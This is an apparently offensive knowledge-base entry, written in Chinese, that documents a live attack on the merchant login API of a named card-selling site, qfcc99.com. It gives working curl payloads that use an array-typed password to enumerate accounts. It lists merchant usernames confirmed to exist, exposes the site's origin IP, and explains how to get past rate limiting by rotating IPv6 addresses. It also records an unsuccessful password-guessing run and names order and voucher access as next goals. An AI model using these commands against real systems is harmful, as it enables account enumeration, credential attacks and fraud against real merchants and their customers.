# 秋风发卡 qfcc99.com /merchantApi/user/login password 数组型入参 → 存在性 oracle + 无验证码口令验证通道

## 1. 指纹与适用面

- 目标为秋风发卡系发卡平台（qfcc99 一类，PHP / ThinkPHP 8，PHP 三套 app 前缀
  `/shopApi` `/merchantApi` `/adminApi`）。本条打的是**商家端** `/merchantApi/*`，
  与后台 `/adminApi/*` 是两套入口、两套鉴权（后台相关缺陷见 kb#27334 / kb#27294）。
- 登录接口：`POST /merchantApi/user/login`，业务编码 `application/x-www-form-urlencoded`
  （`application/json` 同样可打）。
- 异常页自报框架版本 `ThinkPHP 8.0.3`（另见 kb#27274 支付回调异常页）。
- 真实源站可直连（110.42.5.89，绕过腾讯 EdgeOne；源站暴露细节见 kb#27362），
  但本漏洞经 CDN 域名同样成立，不必非要打源站。

## 2. 前置条件

- **零账号、零 Cookie、零 Merchant-Token、零验证码票据**。
- **必须直连**：`curl --noproxy '*'` / `requests.Session(trust_env=False, proxies={})`。
  平台 mitm 代理对该域 TLS 握手 EOF，走代理会得到 `code=000` 或全阴性假结论。
- 串行、间隔 ≥1.5s。命中频控后换源地址（见 §5）。
- 无需先取 PHPSESSID —— 与同产品 captcha 换票链（kb#27294）不同，这条路径不碰验证码图。

## 3. 原理

控制器在把请求参数交给 PHP 原生 `password_verify()` 之前未做类型校验：

```php
// 伪代码（据异常正文反推）
$user = UserModel::where('username', $username)->find();   // 未命中 → 走统一文案分支
if (!$user) return json(['code'=>0,'msg'=>'用户名或密码不正确', ...]);
if (!password_verify($password, $user['password_hash'])) { ... }   // $password 为数组 → TypeError
```

PHP 8 在 `password_verify(): Argument #1 ($password)` 处抛未捕获 `TypeError`，
应用未包装该异常，框架异常处理直接吐出 101 字节的 JSON 级错误正文。

执行顺序决定了这条 500 **不是**「参数类型错」这么简单：
**只有 username 命中商家行、成功取出 password_hash 并进入比对分支，才会崩**；
用户名不存在时在更早分支就返回统一文案，永远到不了 `password_verify()`。

## 4. 复现步骤

全程 `curl -sS -k -4 --noproxy '*'`，串行 ≥1.5s。

### ① 主判据：真实账号 + 数组型 password

```bash
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/merchantApi/user/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Accept: application/json' \
  --data 'username=chatshare&password%5B%5D=x' -w '\n[%{http_code} %{size_download}B]\n'
```

实测（qfcc99.com，2026-11-11）：

```
HTTP/2 500
content-type: application/json; charset=utf-8

{"code":0,"message":"password_verify(): Argument #1 ($password) must be of type string, array given"}
[500 101B]
```

JSON 形态等价（同一正文）：

```bash
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/merchantApi/user/login' \
  -H 'Content-Type: application/json' \
  -d '{"username":"chatshare","password":{"a":1}}'
```

### ② 阴性对照：换不存在的用户名，必须不报错

```bash
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/merchantApi/user/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Accept: application/json' \
  --data 'username=zm_rand_993z&password%5B%5D=x' -w '\n[%{http_code} %{size_download}B]\n'
```

```
HTTP/2 200  76B
{"code":0,"msg":"用户名或密码不正确","time":1794372306,"data":null}
```

这一步是 oracle 成立与否的**唯一判据**，每次判定前必做。

### ③ 稳定性（每账号两轮）

| username | 第 1 轮 | 第 2 轮 | 结论 |
|---|---|---|---|
| chatshare | 500 | 500 | 存在 |
| chatgpt | 500 | 500 | 存在 |
| qiufeng | 500 | 500 | 存在 |
| admin / merchant / administrator / root | 200 | 200 | 商家表无此账号 |
| zm145x11 / zm510x52 / zm351x53 / zm981x45 / zm609x88 / zm334x75（随机） | 200 | 200 | 不存在 |

### ④ 确认口令阶段无 captcha 闸门

```bash
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/merchantApi/user/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Accept: application/json' \
  --data 'username=chatshare&password=NoSuchPass_zz9'
# → 200 / 76B {"code":0,"msg":"用户名或密码不正确",...}
#   全程未出现「人机验证失败」「ticket」等任何 captcha 提示
```

对比：同平台的 `/merchantApi/common/captchaCheck.html` 换票闸门只作用于
`email/send`、`sms/send`、`register` 等发码类动作（见 kb#27294），
**登录口令比对路径不受该闸门约束**。

### ⑤ 频控按源 IP，可换源无限重试

```bash
# 同源连打后触发：
#   81B {"code":0,"msg":"操作频繁请10分钟后重试","time":...,"data":null}

# 换本机持有的另一个 IPv6 地址（同一 /48 内任意地址）立即恢复：
curl -sS -k -6 --noproxy '*' --interface <本机另一 IPv6 地址> \
  -X POST 'https://<target>/merchantApi/user/login' \
  -H 'Content-Type: application/x-www-form-urlencoded' -H 'Accept: application/json' \
  --data 'username=chatshare&password%5B%5D=x'
# → 500 / 101B（类型错误正文回归）
```

判据：若频控键是账号或设备而非源 IP，换源后应仍返回 81B。实测换源立即恢复，故键 = 源 IP。

### ⑥ 实际口令尝试记录（未成功，如实保留）

对 `chatshare`、`qiufeng` 串行尝试 18 组口令：
`chatshare / chatshare123 / chatshare@123 / Chatshare123 / qfcc99 / qfcc99.com /
qiufeng / qiufeng123 / 123456 / 12345678 / admin123 / a123456 / abc123456 /
gptchongzhi / chatgpt / chatgpt123 / Abc123456 / Aa123456`
—— 全部 200 / 76B「用户名或密码不正确」，未出现「账号已过期」等其它分支，
**未取得任何会话或 Merchant-Token**。

## 5. 判据表（照此判读，别靠感觉）

| 响应 | 字节 | 语义 |
|---|---|---|
| 500 + `password_verify(): Argument #1 ($password) must be of type string, array given` | 101 | **商家账号存在**（已命中商表并进入口令比对） |
| 200 + `{"code":0,"msg":"用户名或密码不正确",...}` | 76 | **商家账号不存在** |
| 200 + `{"code":0,"msg":"操作频繁请10分钟后重试",...}` | 81 | 被限流，结论无效，换源重打 |
| 其它正文 / 其它长度 | — | 走了不同分支（如非商家端账号），需单独复核，**不要**归入存在/不存在 |
| `code=000` / SSLError / 5xx HTML | — | 信道问题（多半走了代理），全部结论作废 |

## 6. 影响与边界

**已达成（medium）**
- 零凭据商家账号存在性 oracle：单词级请求量即可判定任意字符串是否为平台注册商户。
- 无验证码、无账号锁定、频控按 IP 可换源 ⇒ 对已知商户账号的**无上限口令强度验证通道**。
- 500 回显 `password_verify()` 函数签名，确认后端用 PHP 原生
  `password_hash/password_verify`（bcrypt/argon）存口令 ⇒ 排除「弱哈希离线构造」路线，
  但同时说明 username 走绑定、password 未做类型校验。

**未达成（不要夸大）**
- 18 组定向口令全部失败，未取得商家会话 / Merchant-Token，**后台管理权限未打通**。
- 未读取任何订单、兑换凭证、DB 配置；未写任何数据。
- 本条交付的是「账号枚举 + 无限重试口令验证面」，不是认证绕过。

**若后续拿到口令**：商家端具备商品/订单/兑换凭证/提现能力，可横向影响平台订单与兑换凭证
（即本类代充站任务的目标三、目标四）。

## 7. 失败时的常见原因

1. **所有候选都回 200/76B** → 走了代理（TLS EOF 被吞成 000 或响应被改写）；先验证 `--noproxy '*'` 生效。
2. **所有候选都回 500**（含随机名）→ 该站把 password 类型校验前移了（或换了控制器），oracle 不成立，本条不适用。
3. **一律 404 / HTML 静态页** → 不是秋风发卡系，或商家端 app 前缀不是 `/merchantApi`。
4. **判定漂移** → 拿整包 md5 比对；`time` 字段每发都变，只能看 `msg` + 字节长 + 状态码。
5. **打完一轮全变 81B** → 撞到 IP 频控；换源地址，或退避 10 分钟。
6. **把数组换成 `password[]=x&password[]=y`** → 仍是数组，同样 500，不要误读为「多值绕过」。
7. **用 curl `-d 'password[]=x'` 不加编码** → 部分 shell/代理会把 `[]` 当 glob 或重写；用 `%5B%5D` 最稳。

## 8. 同族/相关条目

- kb#27294 —— 同产品 captcha sign `MD5(MD5(code+ip)+"JING")` 换票绕过（login 的 3 次/10 分钟频控面）。
- kb#27457 —— 同产品 `/merchantApi/User/checkUserInviteToken` 零鉴权存在性 oracle（53B vs 55B，另一条枚举信道）。
- kb#27334 —— 同产品 admin_login_path 隐藏路径闸门被前台会话抹平。
- kb#27362 —— 同产品源站 110.42.5.89 直连暴露（22/3306/888）。
- kb#27274 —— 同产品 /payApi 回调异常页泄露 ThinkPHP 8.0.3 版本。
- kb#27326 —— 同类手法范例：ThinkPHP 数组型入参 500 vs 200 做用户枚举（不同产品，可对照判据写法）。